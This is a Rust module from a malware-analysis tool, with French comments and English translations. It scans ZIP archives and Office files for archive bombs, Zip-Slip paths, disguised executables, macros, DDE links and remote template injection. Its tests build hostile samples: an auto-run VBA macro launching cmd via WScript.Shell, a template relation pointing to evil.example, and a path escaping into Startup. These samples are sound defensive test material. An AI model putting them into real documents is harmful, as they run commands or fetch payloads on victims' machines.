//! Analyse des archives ZIP et des documents modernes (docx, xlsx, jar, apk…) : contenu, pièges et macros.

use std::io::Read;

use super::content::macro_findings;
use super::kinds::{extension, is_runnable_ext};
use super::model::{Finding, Level};

use multitool_core::i18n::tr;
use multitool_core::tf;

const MAX_ENTRIES: usize = 20_000;
/// Taille maximale lue pour un projet VBA.
const MAX_MEMBER_READ: u64 = 8 * 1024 * 1024;
/// Taille maximale lue pour un fichier `.rels`.
const MAX_RELS_READ: u64 = 1_000_000;

/// Extensions d'archives (utile pour repérer les archives imbriquées).
fn is_archive_ext(ext: &str) -> bool {
    matches!(ext, "zip" | "rar" | "7z" | "gz" | "tgz" | "iso" | "img" | "jar" | "cab" | "xz" | "bz2")
}

/// Types de documents Office / OpenDocument : une archive ZIP qui n'a aucune raison de contenir un programme.
const DOCUMENT_EXTS: [&str; 9] = ["docx", "xlsx", "pptx", "docm", "xlsm", "pptm", "odt", "ods", "odp"];
/// Conteneurs ZIP légitimes qui embarquent du code (jar, apk) ou des documents.
fn is_container(file_ext: &str) -> bool {
    matches!(file_ext, "jar" | "apk" | "dotm") || DOCUMENT_EXTS.contains(&file_ext)
}

/// Ce que le parcours des éléments d'une archive a relevé ; [`report`] en tire ensuite les constats.
#[derive(Default)]
struct Facts {
    /// Taille totale déclarée après extraction, et taille compressée (pour repérer une archive-bombe).
    declared: u64,
    packed: u64,
    encrypted: usize,
    /// Éléments exécutables ou scripts.
    runnable: Vec<String>,
    /// Faux documents : `facture.pdf.exe`.
    double: Vec<String>,
    /// Archives dans l'archive.
    nested: Vec<String>,
    /// Chemins qui sortent du dossier d'extraction (« Zip-Slip »).
    slip: Vec<String>,
    /// Nom du projet VBA s'il y en a un, et son contenu lu pour y chercher des macros suspectes.
    vba: Option<String>,
    vba_scan: Vec<Vec<u8>>,
    /// Vrai si l'archive a la structure d'un document Office moderne.
    ooxml: bool,
    /// Fichiers `.rels` à examiner (relations vers des ressources externes).
    rels: Vec<String>,
    /// Objets embarqués : (nom, nature) avec nature = « dde », « embedded » ou « activex ».
    embedded: Vec<(String, &'static str)>,
    /// `.rels` qui pointent vers une ressource distante.
    external: Vec<String>,
}

/// Examine une archive ZIP (et les documents Office, qui en sont) sans rien extraire : archive-bombe, chemins piégés (Zip-Slip), programmes déguisés ou cachés, éléments chiffrés, archives imbriquées, macros, liens DDE et objets distants.
pub fn analyze_zip(bytes: &[u8], file_ext: &str) -> Vec<Finding> {
    let mut zip = match zip::ZipArchive::new(std::io::Cursor::new(bytes)) {
        Ok(z) => z,
        Err(e) => {
            return vec![Finding::new(Level::Medium, tr("Archive illisible", "Unreadable archive"), tf!("Le fichier annonce une archive ZIP mais ne peut pas être lue ({e}). Corrompue, tronquée ou construite pour tromper les outils.", "The file claims to be a ZIP archive but cannot be read ({e}). Corrupted, truncated or built to fool tools."), tr("Retéléchargez-la ; n'en extrayez rien tant qu'elle n'est pas saine.", "Download it again; do not extract anything from it until it is healthy."))];
        }
    };
    let count = zip.len();
    let mut out = vec![Finding::info(tr("Contenu de l'archive", "Archive contents"), tf!("{count} élément(s).", "{count} item(s)."))];
    if count > MAX_ENTRIES {
        out.push(Finding::new(Level::Medium, tr("Nombre d'éléments démesuré", "Excessive number of items"), tf!("{count} éléments : l'analyse est limitée aux {MAX_ENTRIES} premiers. Typique d'une archive-bombe.", "{count} items: the analysis is limited to the first {MAX_ENTRIES}. Typical of an archive bomb."), tr("Ne l'extrayez pas.", "Do not extract it.")));
    }
    let mut facts = scan_entries(&mut zip, file_ext);
    find_external_relations(&mut zip, &mut facts);
    out.extend(report(&facts, file_ext));
    out
}

/// Première passe : parcourt les en-têtes de chaque élément (sans les extraire) et note ce qui est suspect.
fn scan_entries(zip: &mut zip::ZipArchive<std::io::Cursor<&[u8]>>, file_ext: &str) -> Facts {
    let mut facts = Facts::default();
    for i in 0..zip.len().min(MAX_ENTRIES) {
        let Ok(entry) = zip.by_index_raw(i) else { continue };
        let name = entry.name().to_string();
        let (size, encrypted) = (entry.size(), entry.encrypted());
        facts.declared = facts.declared.saturating_add(size);
        facts.packed = facts.packed.saturating_add(entry.compressed_size());
        if encrypted {
            facts.encrypted += 1;
        }
        drop(entry);

        let lower = name.to_lowercase();
        let norm = lower.replace('\\', "/");
        let escapes = norm.starts_with('/') || norm.contains("../") || norm.starts_with("..") || (norm.len() > 2 && norm.as_bytes()[1] == b':');
        if escapes {
            facts.slip.push(name.clone());
        }
        if norm.ends_with('/') {
            continue; // un dossier
        }
        if lower == "[content_types].xml" || lower.starts_with("word/") || lower.starts_with("xl/") || lower.starts_with("ppt/") {
            facts.ooxml = true;
        }
        if lower.ends_with("vbaproject.bin") {
            facts.vba = Some(name);
            if !encrypted && size <= MAX_MEMBER_READ {
                facts.vba_scan.extend(read_member(zip, i, MAX_MEMBER_READ));
            }
            continue;
        }

        let ext = extension(&name);
        if is_runnable_ext(&ext) {
            if has_document_extension_before(&name) {
                facts.double.push(name.clone());
            }
            // Les .class d'un jar ou d'un apk sont normaux : on ne les compte pas comme programmes.
            if !(file_ext == "jar" || file_ext == "apk") || ext != "class" {
                facts.runnable.push(name.clone());
            }
        }
        if is_archive_ext(&ext) && ext != "jar" {
            facts.nested.push(name.clone());
        }
        if lower.ends_with(".rels") && !encrypted && size < MAX_RELS_READ {
            facts.rels.push(name.clone());
        }
        if lower.contains("ddelink") {
            facts.embedded.push((name, "dde"));
        } else if lower.contains("activex") {
            facts.embedded.push((name, "activex"));
        } else if lower.contains("oleobject") || lower.contains("/embeddings/") {
            facts.embedded.push((name, "embedded"));
        }
    }
    facts
}

/// `facture.pdf.exe` : la dernière extension est celle d'un programme, l'avant-dernière celle d'un document.
fn has_document_extension_before(name: &str) -> bool {
    let file = name.rsplit(['/', '\\']).next().unwrap_or(name);
    let parts: Vec<&str> = file.split('.').collect();
    parts.len() >= 3 && matches!(parts[parts.len() - 2].to_lowercase().as_str(), "pdf" | "doc" | "docx" | "xls" | "xlsx" | "jpg" | "jpeg" | "png" | "txt" | "mp3" | "mp4")
}

/// Lit (au plus `limit` octets) le contenu d'un élément ; `None` s'il est illisible.
fn read_member(zip: &mut zip::ZipArchive<std::io::Cursor<&[u8]>>, index: usize, limit: u64) -> Option<Vec<u8>> {
    let mut entry = zip.by_index(index).ok()?;
    let mut buffer = Vec::new();
    entry.by_ref().take(limit).read_to_end(&mut buffer).ok()?;
    Some(buffer)
}

/// Seconde passe : lit les fichiers `.rels` et repère ceux qui pointent vers une ressource distante
/// (modèle ou objet téléchargé à l'ouverture du document, technique d'« injection de modèle »).
fn find_external_relations(zip: &mut zip::ZipArchive<std::io::Cursor<&[u8]>>, facts: &mut Facts) {
    for name in std::mem::take(&mut facts.rels) {
        let Ok(mut entry) = zip.by_name(&name) else { continue };
        let mut text = String::new();
        let _ = entry.by_ref().take(MAX_RELS_READ).read_to_string(&mut text);
        let text = text.to_lowercase();
        let remote = text.contains("targetmode=\"external\"");
        if remote && ["attachedtemplate", "oleobject", "frame", "subdocument"].iter().any(|k| text.contains(k)) {
            facts.external.push(name);
        }
    }
}

/// Transforme les observations en constats lisibles, du plus grave au plus anodin.
fn report(facts: &Facts, file_ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let ratio = facts.declared.checked_div(facts.packed).unwrap_or(0);
    if facts.declared > 4 * 1024 * 1024 * 1024 || (ratio > 200 && facts.declared > 100 * 1024 * 1024) {
        out.push(Finding::new(Level::High, tr("Archive-bombe probable", "Probable archive bomb"), tf!("Taille déclarée après extraction : {} Mo pour {} Ko compressés (rapport {}×). L'extraire peut saturer le disque.", "Declared size after extraction: {} MB for {} KB compressed (ratio {}×). Extracting it can fill the disk.", facts.declared / 1024 / 1024, facts.packed / 1024, ratio), tr("Ne l'extrayez pas.", "Do not extract it.")));
    }
    if let Some(first) = facts.slip.first() {
        out.push(Finding::new(Level::High, tr("Chemins piégés dans l'archive (Zip-Slip)", "Booby-trapped paths in the archive (Zip-Slip)"), tf!("Des éléments sortent du dossier d'extraction ou visent un chemin absolu, par exemple « {first} ». Certains outils d'extraction les écriraient n'importe où sur le disque.", "Some items leave the extraction folder or point to an absolute path, for example “{first}”. Some extraction tools would write them anywhere on the disk."), tr("Ne l'extrayez pas avec un outil non mis à jour.", "Do not extract it with a tool that is not up to date.")));
    }
    if facts.encrypted > 0 {
        out.push(Finding::new(Level::Medium, tr("Éléments protégés par mot de passe", "Password-protected items"), tf!("{} élément(s) chiffré(s) : leur contenu ne peut pas être analysé. Les logiciels malveillants envoyés par courriel utilisent souvent ce procédé pour échapper aux antivirus.", "{} encrypted item(s): their content cannot be analysed. Malware sent by email often uses this trick to escape antivirus software.", facts.encrypted), tr("Extrayez-les seulement si vous attendiez ce fichier, puis analysez le résultat.", "Extract them only if you were expecting this file, then analyse the result.")));
    }
    if let Some(first) = facts.double.first() {
        out.push(Finding::new(Level::Critical, tr("Programme déguisé dans l'archive", "Program disguised in the archive"), tf!("« {first} » : fausse extension de document devant une extension de programme.", "“{first}”: a fake document extension in front of a program extension."), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    if let Some(first) = facts.runnable.first() {
        if !is_container(file_ext) {
            let shown: Vec<&str> = facts.runnable.iter().take(3).map(String::as_str).collect();
            out.push(Finding::new(Level::Medium, tr("Programmes ou scripts dans l'archive", "Programs or scripts in the archive"), tf!("{} élément(s) exécutable(s), dont : {}.", "{} executable item(s), including: {}.", facts.runnable.len(), shown.join(", ")), tr("Extrayez-les dans un dossier séparé, puis analysez-les un à un avant d'en lancer un.", "Extract them into a separate folder, then analyse them one by one before running any.")));
        } else if DOCUMENT_EXTS.contains(&file_ext) {
            out.push(Finding::new(Level::High, tr("Programme caché dans un document", "Program hidden in a document"), tf!("Un document Office ne contient jamais de programme, mais celui-ci embarque « {first} ».", "An Office document never contains a program, but this one embeds “{first}”."), tr("Ne l'ouvrez pas.", "Do not open it.")));
        }
    }
    if let Some(first) = facts.nested.first() {
        out.push(Finding::new(Level::Low, tr("Archive dans l'archive", "Archive inside the archive"), tf!("« {first} » : les archives imbriquées servent à cacher le contenu aux analyseurs.", "“{first}”: nested archives are used to hide the contents from scanners."), tr("Analysez aussi son contenu une fois extrait.", "Also analyse its contents once extracted.")));
    }
    out.extend(macro_report(facts, file_ext));
    if let Some(first) = facts.external.first() {
        out.push(Finding::new(Level::High, tr("Document qui charge un modèle ou un objet distant", "Document that loads a remote template or object"), tf!("« {first} » désigne une ressource externe : le document télécharge du contenu à l'ouverture (injection de modèle).", "“{first}” points to an external resource: the document downloads content when opened (template injection)."), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    if facts.ooxml {
        out.extend(embedded_report(facts));
    }
    out
}

/// Constats sur les macros VBA d'un document Office moderne.
fn macro_report(facts: &Facts, file_ext: &str) -> Vec<Finding> {
    let Some(project) = &facts.vba else {
        let announces_macros = matches!(file_ext, "docm" | "xlsm" | "pptm" | "dotm" | "xlam");
        if announces_macros && facts.ooxml {
            return vec![Finding::info(tr("Format avec macros", "Format with macros"), tr("L'extension annonce un document pouvant contenir des macros ; aucune n'a été trouvée.", "The extension says the document can contain macros; none were found."))];
        }
        return Vec::new();
    };
    let found: Vec<Finding> = facts.vba_scan.iter().flat_map(|data| macro_findings(data, tr("Document Office moderne", "Modern Office document"))).collect();
    if !found.is_empty() {
        return found;
    }
    vec![Finding::new(Level::Medium, tr("Document Office moderne : contient des macros", "Modern Office document: contains macros"), tf!("Le fichier « {project} » contient du code VBA.", "The file “{project}” contains VBA code."), tr("N'activez les macros que si vous attendiez ce document d'une source de confiance.", "Enable macros only if you were expecting this document from a trusted source."))]
}

/// Constats sur les liens DDE, objets intégrés et contrôles ActiveX d'un document Office.
fn embedded_report(facts: &Facts) -> Vec<Finding> {
    let count = |kind: &str| facts.embedded.iter().filter(|(_, k)| *k == kind).count();
    let mut out = Vec::new();
    if count("dde") > 0 {
        out.push(Finding::new(Level::High, tr("Liens DDE dans le document", "DDE links in the document"), tr("DDE permet de lancer une commande depuis un document.", "DDE lets a document run a command."), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    if count("embedded") > 0 {
        out.push(Finding::new(Level::Medium, tr("Objets intégrés au document", "Objects embedded in the document"), tf!("{} objet(s) intégré(s) : des fichiers cachés dans le document.", "{} embedded object(s): files hidden in the document.", count("embedded")), tr("Ne double-cliquez sur aucun objet intégré.", "Do not double-click any embedded object.")));
    }
    if count("activex") > 0 {
        out.push(Finding::new(Level::Medium, tr("Contrôles ActiveX", "ActiveX controls"), tr("Le document embarque des contrôles ActiveX, exploités par d'anciennes attaques.", "The document embeds ActiveX controls, exploited by old attacks."), tr("N'autorisez pas leur exécution.", "Do not allow them to run.")));
    }
    out
}

/// Archives que l'on ne sait pas ouvrir.
pub fn opaque_archive(label: &str) -> Finding {
    Finding::new(Level::Low, tr("Contenu non analysé", "Content not analysed"), tf!("{label} : le contenu n'a pas été ouvert. Un programme malveillant peut s'y trouver.", "{label}: the content was not opened. A malicious program may be inside."), tr("Extrayez l'archive dans un dossier séparé, puis analysez chaque fichier avec cet outil.", "Extract the archive into a separate folder, then analyse each file with this tool."))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn build(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut buf = std::io::Cursor::new(Vec::new());
        {
            let mut w = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
            for (name, data) in files {
                w.start_file(*name, opts).unwrap();
                w.write_all(data).unwrap();
            }
            w.finish().unwrap();
        }
        buf.into_inner()
    }

    fn has(f: &[Finding], start: &str) -> Option<Level> {
        f.iter().find(|f| f.title.starts_with(start)).map(|f| f.level)
    }

    fn titles(f: &[Finding]) -> Vec<String> {
        f.iter().map(|f| f.title.clone()).collect()
    }

    #[test]
    fn executables_and_double_extensions_in_zip() {
        let z = build(&[("facture.pdf.exe", b"MZ"), ("readme.txt", b"hello"), ("outil.exe", b"MZ")]);
        let f = analyze_zip(&z, "zip");
        assert_eq!(has(&f, "Programme déguisé dans l'archive"), Some(Level::Critical), "{:?}", titles(&f));
        assert_eq!(has(&f, "Programmes ou scripts dans l'archive"), Some(Level::Medium));
    }

    #[test]
    fn a_plain_zip_is_quiet() {
        let z = build(&[("notes.txt", b"hello"), ("photo.jpg", b"jpeg")]);
        let f = analyze_zip(&z, "zip");
        assert!(f.iter().all(|f| f.level == Level::Info), "{:?}", titles(&f));
    }

    #[test]
    fn zip_slip_paths_are_flagged() {
        let z = build(&[("../../Startup/evil.bat", b"x"), ("ok.txt", b"y")]);
        let f = analyze_zip(&z, "zip");
        assert_eq!(has(&f, "Chemins piégés"), Some(Level::High), "{:?}", titles(&f));
    }

    #[test]
    fn nested_archives_are_noted() {
        let inner = build(&[("a.txt", b"x")]);
        let z = build(&[("inner.zip", &inner)]);
        assert_eq!(has(&analyze_zip(&z, "zip"), "Archive dans l'archive"), Some(Level::Low));
    }

    #[test]
    fn office_macros_are_found_inside_modern_documents() {
        let vba = b"_VBA_PROJECT Attribute VB_Name = \"ThisDocument\" Sub Document_Open() CreateObject(\"WScript.Shell\").Run \"cmd\" End Sub";
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/vbaProject.bin", vba)]);
        let f = analyze_zip(&z, "docm");
        assert_eq!(has(&f, "Document Office moderne : macro qui se lance seule"), Some(Level::Critical), "{:?}", titles(&f));
        let clean = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>")]);
        assert!(analyze_zip(&clean, "docx").iter().all(|f| f.level == Level::Info));
    }

    #[test]
    fn remote_template_injection_is_flagged() {
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>"#;
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/_rels/settings.xml.rels", rels)]);
        assert_eq!(has(&analyze_zip(&z, "docx"), "Document qui charge un modèle"), Some(Level::High));
    }

    #[test]
    fn programs_inside_office_documents_are_high() {
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/payload.exe", b"MZ")]);
        assert_eq!(has(&analyze_zip(&z, "docx"), "Programme caché dans un document"), Some(Level::High));
    }

    #[test]
    fn broken_zip_is_reported() {
        let mut z = build(&[("a.txt", b"hello world")]);
        z.truncate(z.len() - 10);
        assert_eq!(has(&analyze_zip(&z, "zip"), "Archive illisible"), Some(Level::Medium));
    }
}
